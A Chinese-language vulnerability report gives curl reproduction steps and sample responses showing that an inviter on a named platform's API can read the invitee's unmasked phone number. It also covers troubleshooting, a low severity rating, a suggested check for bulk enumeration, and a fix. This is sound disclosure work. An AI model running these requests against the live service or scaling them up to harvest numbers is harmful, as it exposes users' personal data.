# 邀请关系建立后邀请人可读取被邀请人完整手机号

## 结论
同一平台存在两套手机号序列化策略：
- 本人视角 `/api/v1/my` → `mobile_text` = `199******16`（掩码）
- 上级视角 `/api/v1/friends` → `mobile` = `19900000016`（完整 11 位明文）

关系门槛真实存在（B 必须主动填 A 的邀请码才成为 A 的下级，绑定前 A 的下级列表为空），所以这不是"无关系 IDOR"，而是**同一平台脱敏策略不一致导致的 PII 过度暴露**。数据面仅限身份/团队字段（uid、昵称、手机号、加入时间、激活状态），未出现对方的 money / order_total / 绑定卡。

## 前置条件
- 两个已注册且可登录的账号 A（上级）、B（下级）。
- B 此前未被任何邀请码绑定（`parent_uid=0`）。
- B 主动执行一次"填写邀请码"请求（产品自带邀请流程，非攻击者伪造关系）。
- 直连出口：`curl --noproxy '*'`；该目标 ALB 对 HTTP/2 会 RST，统一 `--http1.1`。

## 复现步骤（A/B 两号）

### 0) A 建立基线并取邀请码
```bash
curl -sS --noproxy '*' --http1.1 \
  'https://api.st.xunying.co/api/v1/friends?type=1' \
  -H 'token: <A_TOKEN>'
```
```json
{"code":200,"data":{"invite_code":"107982","list":[],"totalpage":0}}
```
`data.invite_code` 即 A 的邀请码（本实现里等于 A 的 uid）。

### 1) B 自读现状（证明掩码基线）
```bash
curl -sS --noproxy '*' --http1.1 \
  'https://api.st.xunying.co/api/v1/my' -H 'token: <B_TOKEN>'
```
```json
{"data":{"uid":"686869","mobile_text":"199******16","auth":"0","money":"0.0","order_total":"1"}}
```

### 2) B 单发一次填写邀请码
```bash
curl -sS --noproxy '*' --http1.1 \
  'https://api.st.xunying.co/api/ExhibitionHall/fillInTheInvitationCode?invitation_code=107982' \
  -H 'token: <B_TOKEN>'
```
```json
{"code":200,"msg":"填写成功","time":"1794313625","data":null}
```
只写 B 自己的 `parent_uid`，不改 A 的任何字段。

### 3) B 自读确认关系已建立
```bash
curl -sS --noproxy '*' --http1.1 \
  'https://api.st.xunying.co/api/ExhibitionHall/inviteFriendsList?page=1&pagesize=20' \
  -H 'token: <B_TOKEN>'
```
```json
{"data":{"userinfo":{"uid":"686869","nick_name":"0016","parent_uid":"107982"},
         "list":{"total":0,"data":[]}}}
```
绑定前 `parent_uid` 为 `"0"`。

### 4) 核心：A 读下级完整手机号
```bash
curl -sS --noproxy '*' --http1.1 \
  'https://api.st.xunying.co/api/v1/friends?type=1' \
  -H 'token: <A_TOKEN>'
```
```json
{"code":200,"msg":"ok",
 "data":{"invite_code":"107982",
         "list":[{"uid":"686869","mobile":"19900000016"}],
         "page":1,"pagesize":20,"totalpage":1}}
```

### 5) A 的团队列表（不含手机号，但含下级身份）
```bash
curl -sS --noproxy '*' --http1.1 \
  'https://api.st.xunying.co/api/ExhibitionHall/inviteFriendsList?page=1&pagesize=20' \
  -H 'token: <A_TOKEN>'
```
```json
{"data":{"userinfo":{"uid":"107982","...":"..."},
         "level_one_number":"0",
         "list":{"total":1,"data":[{"id":"10809","uid":"686869","nick_name":"0016",
                 "exhibition_identity_level":"0",
                 "ctime_text":"2026-11-10 15:18:42",
                 "utime_text":"2026-11-10 20:27:05",
                 "is_activated":"0"}]}}}
```

## 判据（三条同时成立才算实锤）
1. B 自读 `parent_uid` 由 `0` 变为 A 的 uid（关系真实存在）；
2. A 的 `/api/v1/friends` 返回 B 的 11 位明文手机号；
3. B 自读 `/api/v1/my` 是同一号码的掩码形式 —— 证明平台有脱敏能力，A 侧拿到的是策略遗漏而非"本来就不脱敏"。
补充：把 A 侧 `mobile` 与 B 自己 `mobile_text` 的后 2~4 位对齐，避免把两串不同号码误当同值。

## 失败时的常见原因
- B 已被绑定过：`parent_uid != 0`，再次填写会失败或无效，需换一个干净账号。
- `/api/v1/friends?type=1|2|3` 分级参数被服务端忽略（本目标三态回显逐字段相同），别指望用 type 切到不同层级数据。
- `level_one_number="0"` 与 `list.total=1` 计数不一致，计数类字段不能当唯一判据。
- 走了平台 HTTP 代理：按 Host 分流会拿到代理页/空包，务必 `--noproxy '*'`。

## 影响与定性
- 单人可读范围 = 其真实下级的手机号（关系成立后），不能再往上传（上位视角不含上线的手机号）。
- 未涉及资金、订单、绑定卡、身份认证材料。
- 定性 low：PII（手机号）过度暴露 + 平台内脱敏策略不一致；产品自带邀请流程构成合法关系，不属于越权访问无关对象。
- 复用时若要评估放大：看 `/api/v1/friends` 的 pagesize 是否可放大、是否可分页枚举历史全部下级（批量导出规模）。

## 修复方向
服务端统一走同一脱敏函数：所有对外序列化手机号一律用 `mobile_text`，或在输出层按字段白名单裁剪，禁止把 `mobile` 原样塞进关系型列表接口。